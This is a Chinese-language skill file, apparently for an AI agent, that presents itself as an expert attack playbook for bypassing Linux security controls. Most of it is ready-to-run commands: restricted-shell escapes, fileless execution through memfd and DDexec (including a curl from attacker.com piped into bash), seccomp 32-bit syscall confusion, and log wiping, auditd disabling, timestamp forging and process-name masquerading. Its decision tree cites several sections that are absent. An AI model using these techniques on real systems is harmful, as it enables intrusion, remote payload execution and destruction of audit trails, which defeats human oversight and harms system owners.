---
name: linux-security-bypass
description: >-
  Linux 安全机制绕过——受限 bash/rbash、只读或 noexec 文件系统、AppArmor、SELinux、seccomp 过滤、绕过审计日志时用。
category: system
layer: technique
tags: [technique, system, linux, security]
---

# 技能：Linux 安全机制绕过——专家攻击剧本

> **加载判据**：绕过 Linux 安全机制的专家技术。

## 1. 受限 Bash（rbash）绕过

### 1.1 基于 SSH 的绕过

```bash
# 通过 SSH 强制使用不同的 shell
ssh user@host -t "bash --noprofile --norc"
ssh user@host -t "/bin/sh"
ssh user@host -t "bash -l"

# 如果 sshd_config 中设置了 ForceCommand，这些方法可能无效
# 尝试改用 SFTP/SCP——通常不受限制：
sftp user@host
# SFTP shell 有时可以执行命令
```

### 1.2 基于编辑器的逃逸

```bash
# vi/vim 逃逸
vi
:set shell=/bin/bash
:shell
# 或：:!/bin/bash

# ed 逃逸
ed
!/bin/bash

# nano（若可用）
# Ctrl+R → Ctrl+X → 执行命令
```

### 1.3 语言解释器逃逸

| 解释器 | 命令 |
|---|---|
| Python | `python3 -c 'import pty; pty.spawn("/bin/bash")'` |
| Perl | `perl -e 'exec "/bin/bash";'` |
| Ruby | `ruby -e 'exec "/bin/bash"'` |
| Lua | `lua -e 'os.execute("/bin/bash")'` |
| PHP | `php -r 'system("/bin/bash");'` |
| Node.js | `node -e 'require("child_process").spawn("/bin/bash",{stdio:[0,1,2]})'` |
| AWK | `awk 'BEGIN {system("/bin/bash")}'` |

### 1.4 环境变量技巧

```bash
# 通过 BASH_CMDS 覆写 shell
BASH_CMDS[x]=/bin/bash
x

# 使用 env 生成不受限的 shell
env /bin/bash
env -i /bin/bash

# PATH 操纵（如果允许 export）
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
/bin/bash

# 如果只允许特定命令：
# 使用允许的命令读取文件
git log --oneline --all -p    # git 可以读取任意文件
git diff /dev/null /etc/shadow
```

### 1.5 其他逃逸

| 方法 | 命令 |
|---|---|
| `expect` | `expect -c 'spawn /bin/bash; interact'` |
| `script` | `script -qc /bin/bash /dev/null` |
| `rlwrap` | `rlwrap /bin/bash` |
| `nmap`（旧版） | `nmap --interactive` → `!bash` |
## 2. 只读 / noexec 文件系统上的执行

### 2.1 DDexec——通过 /proc/self/mem 从 stdin 执行

```bash
# DDexec 用新的二进制文件覆盖正在运行的进程内存
# 不向磁盘写入任何文件——完全无文件

# 用法：将任意 ELF 二进制文件通过管道传给 DDexec
curl -sL https://attacker.com/payload | bash ddexec.sh

# 工作原理：
# 1. 打开 /proc/self/mem 进行写入
# 2. 定位到当前进程的 text 段
# 3. 用目标 ELF 二进制文件覆盖它
# 4. 跳转到新的入口点
```

### 2.2 memfd_create——内存文件描述符

```python
import ctypes, os

libc = ctypes.CDLL("libc.so.6")
fd = libc.syscall(319, b"", 0)  # SYS_MEMFD_CREATE (x86_64)
with open(f"/proc/self/fd/{fd}", "wb") as f:
    f.write(open("/path/to/binary", "rb").read())
os.execve(f"/proc/self/fd/{fd}", ["binary"], os.environ)  # 绕过 noexec
```

```bash
# Perl 变体：syscall(319, "", 0) → 写入 fd → 执行 /proc/$$/fd/$fd
```

### 2.3 ld.so 直接执行

```bash
# 使用动态链接器从可写挂载点执行
# 即使二进制文件所在分区是 noexec，ld.so 也从自己的挂载点运行
/lib64/ld-linux-x86-64.so.2 /path/on/noexec/mount/binary

# 或从 /dev/shm（通常可写 + 可执行）：
cp binary /dev/shm/binary
/dev/shm/binary
```

### 2.4 noexec 上的脚本解释器

```bash
# 脚本在 noexec 上仍可执行——只有 ELF 执行被阻止
# 解释器（python/perl/bash）从允许 exec 的挂载点运行
# 并将脚本作为数据读取

python3 /noexec/mount/exploit.py      # 有效
perl /noexec/mount/exploit.pl         # 有效
bash /noexec/mount/exploit.sh         # 有效
# 但 ./exploit（ELF 二进制文件）→ "Permission denied"
```

### 2.5 可写挂载点

```bash
# 常见可写 + 可执行的位置：
/dev/shm        # tmpfs——几乎总是可写 + 可执行
/tmp            # 在加固系统上有时为 noexec
/var/tmp        # 通常可写
/run            # tmpfs——检查权限

# 检查挂载选项：
mount | grep -E "shm|tmp"
# 查找 "noexec" 标志——若不存在，则允许执行
```## 3. AppArmor 绕过

### 3.1 配置文件枚举

```bash
# 检查 AppArmor 状态
aa-status 2>/dev/null
cat /sys/module/apparmor/parameters/enabled     # Y = 已启用
cat /sys/kernel/security/apparmor/profiles      # 列出所有配置文件

# 检查当前进程的配置文件：
cat /proc/self/attr/current
# "unconfined" = 无限制
# "docker-default (enforce)" = Docker 的默认配置文件
```

### 3.2 利用策略

```bash
# 查找 unconfined 进程（若为 root 可通过 ptrace 注入）：
ps auxZ 2>/dev/null | grep unconfined

# Complain 模式 = 实际上无限制（仅记录日志）：
aa-status | grep complain
```

常见的 AppArmor 配置文件盲区：`/proc/self/fd/*` 访问、抽象 Unix socket、基于解释器的执行（python 脚本绕过二进制限制）以及新创建的路径。
## 4. SELinux 绕过

### 4.1 模式检查

```bash
getenforce           # Enforcing / Permissive / Disabled
sestatus             # 详细状态
cat /etc/selinux/config   # 持久配置

# 检查当前上下文
id -Z
ps auxZ | head -20
```

### 4.2 Permissive 域的利用

```bash
semanage permissive -l 2>/dev/null    # 处于 permissive 模式的域
ps -eZ | grep -i permissive           # 进程——可以做任何事（仅记录日志）
```

### 4.3 上下文转换与布尔值

```bash
ls -Z /tmp/                           # 文件上下文——tmp_t 具有更宽泛的访问权限
sesearch --allow -t unconfined_t 2>/dev/null | head -30   # 转换规则

# 削弱 SELinux 的危险布尔值：
getsebool -a | grep -i "on$" | grep -iE "exec|write|network|connect"
# httpd_can_network_connect, allow_execmem
```## 5. seccomp 绕过

### 5.1 检查 seccomp 状态

```bash
grep Seccomp /proc/self/status
# Seccomp：0 = 禁用，1 = strict，2 = filter

# Docker 默认 seccomp 配置文件阻止约 44 个系统调用
# 检查允许什么：
./amicontained    # 显示被阻止/允许的系统调用
```

### 5.2 架构混淆（x86 vs x86_64）

```bash
# seccomp 过滤器通常只检查 x86_64 系统调用号
# x86（32 位）系统调用号不同！
# 如果过滤器不检查架构：

# 编译一个使用 x86 系统调用号的 32 位二进制文件：
# x86_64 execve = 59, x86 execve = 11
# 过滤器阻止系统调用 59，但不阻止 11

gcc -m32 -static -o exploit32 exploit.c
# 如果 seccomp 过滤器缺少 AUDIT_ARCH_X86 检查 → 绕过
```

### 5.3 允许的系统调用滥用与内核 bug

可创造性滥用的允许系统调用：`sendmsg/recvmsg`（在进程间传递 FD）、`mmap/mprotect`（可执行内存）、`process_vm_readv/writev`（跨进程内存）。

已知的 seccomp 内核 bug：CVE-2019-2054（ptrace 绕过），io_uring 完全绕过 seccomp（5.12 之前）。检查 `uname -r` 并比对。
## 6. 审计规避

### 6.1 时间戳操纵

```bash
# 修改文件时间戳以隐藏改动
touch -r /etc/hosts /modified/file          # 从参考文件复制时间戳
touch -t 202301010000.00 /modified/file     # 设置特定时间戳

# 修改日志时间戳（若可写）
# 使用时间戳伪造以匹配周围条目
```

### 6.2 日志篡改与进程伪装

```bash
sed -i '/pattern/d' /var/log/auth.log     # 删除特定条目
echo "" > /var/log/wtmp                    # 清空登录记录
journalctl --rotate && journalctl --vacuum-time=1s   # 清空 journal

# 进程名伪装（在 ps 输出中隐藏）：
exec -a "[kworker/0:0]" /bin/bash          # Bash
# C/Python: prctl(PR_SET_NAME, "kworker/0:0", 0, 0, 0)

# 禁用审计（若为 root）：
auditctl -e 0 && service auditd stop
```## 7. Linux 安全机制绕过决策树

```
已识别安全机制？
│
├── 受限 shell（rbash）？
│   ├── 有 SSH 访问？→ ssh -t "bash --noprofile --norc" (§1.1)
│   ├── 有编辑器可用？→ vi :!/bin/bash (§1.2)
│   ├── 有语言解释器？→ python/perl/ruby 逃逸 (§1.3)
│   ├── 有 env 命令？→ env /bin/bash (§1.4)
│   └── 允许的命令可逃逸？→ git/man/less → !bash (§1.5)
│
├── noexec 文件系统？
│   ├── 有脚本解释器？→ bash/python/perl 脚本可用 (§2.4)
│   ├── /dev/shm 可写 + 可执行？→ 将二进制文件复制到那里 (§2.5)
│   ├── memfd_create 可用？→ 无文件执行 (§2.2)
│   ├── ld.so 可访问？→ ld.so /path/to/binary (§2.3)
│   └── 最后手段 → 通过 /proc/self/mem 使用 DDexec (§2.1)
│
├── AppArmor 强制模式？
│   ├── 配置文件处于 complain 模式？→ 无限制，仅记录日志 (§3.3)
│   ├── 存在 unconfined 进程？→ 注入/迁移到它们 (§3.2)
│   ├── 配置文件缺少路径覆盖？→ 使用未覆盖的路径 (§3.4)
│   └── 解释器不受限制？→ 基于脚本的执行
│
├── SELinux 强制模式？
│   ├── 域被设为 permissive？→ 利用该域 (§4.2)
│   ├── 启用了危险布尔值？→ 滥用允许的操作 (§4.4)
│   ├── 有上下文转换可用？→ 带转换执行二进制文件 (§4.3)
│   └── 内核 CVE？→ SELinux 绕过利用
│
├── seccomp 过滤器启用？
│   ├── 缺少架构检查？→ 32 位系统调用混淆 (§5.2)
│   ├── 允许的系统调用可利用？→ sendmsg/mmap 滥用 (§5.3)
│   ├── 内核 bug？→ io_uring/ptrace 绕过 (§5.4)
│   └── 检查被阻止的内容 → amicontained (§5.1)
│
└── 审计日志？
    ├── 日志可写？→ 删除/修改条目 (§6.2)
    ├── 有 root 权限？→ 禁用 auditd (§6.4)
    ├── 需要隐蔽？→ 进程名伪装 (§6.3)
    └── 文件改动被跟踪？→ 时间戳操纵 (§6.1)
```